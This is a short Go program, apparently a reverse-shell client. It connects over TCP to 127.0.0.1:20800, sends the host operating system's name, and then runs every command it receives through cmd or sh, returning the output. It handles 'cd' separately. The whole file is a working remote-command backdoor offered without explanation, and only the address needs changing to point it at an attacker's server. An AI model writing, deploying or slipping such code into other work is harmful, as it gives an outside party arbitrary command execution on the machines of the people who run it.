package main

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
)

func pol(readercmd *bufio.Reader, oss string) (string, error) {
	command, err := readercmd.ReadString('\n')
	if err != nil {
		fmt.Println(err)
		return "", err
	}
	command = strings.TrimSpace(command)
	if strings.HasPrefix(command, "cd") {
		dir := strings.TrimPrefix(command, "cd ")
		if dir == "~" {
			if oss == "windows" {
				dir = os.Getenv("USERPROFILE")
			} else {
				dir = os.Getenv("HOME")
			}
		}
		err := os.Chdir(dir)
		if err != nil {
			return "cd: " + err.Error() + "\n", nil
		} else {
			wd, _ := os.Getwd()
			wd = strings.TrimSpace(wd) + "\n"
			return wd, err
		}
	}
	var cmd *exec.Cmd
	if oss == "windows" {
		cmd = exec.Command("cmd", "/C", command)
	} else {
		cmd = exec.Command("sh", "-c", command)
	}
	output, err := cmd.CombinedOutput()
	if err != nil {
		return string(output) + "\n", nil
	}
	out := strings.TrimSpace(string(output)) + "\n"
	return string(out), nil
}

func main() {
	oss := runtime.GOOS
	client, err := net.Dial("tcp", "127.0.0.1:20800")
	if err != nil {
		fmt.Println(err)
	}
	writer := bufio.NewWriter(client)
	_, err = writer.WriteString(oss + "\n")
	writer.Flush()
	readercmd := bufio.NewReader(client)
	defer client.Close()
	for {
		output, err := pol(readercmd, oss)
		if err != nil {
			break
		}
		_, err = writer.WriteString(output)
		if err != nil {
			break
		}
		writer.Flush()
	}
}
